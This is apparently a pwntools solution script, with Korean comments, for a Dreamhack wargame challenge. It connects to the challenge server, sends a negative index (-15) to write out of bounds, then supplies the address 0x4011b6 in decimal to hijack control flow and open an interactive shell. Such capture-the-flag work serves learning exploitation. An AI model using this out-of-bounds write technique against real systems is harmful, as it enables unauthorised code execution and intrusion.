from pwn import *

# 드림핵 서버 접속
p = remote('host8.dreamhack.games', 15127)

# 인덱스 변경을 위해 -15 전달
p.sendlineafter(b'val: ', b'-15')

# 16진수 주소(0x4011b6)를 10진수로 변환하여 전송
# 0x4011b6 -> 4198838
p.sendlineafter(b'val: ', b'4198838')

# 쉘 획득
p.interactive()
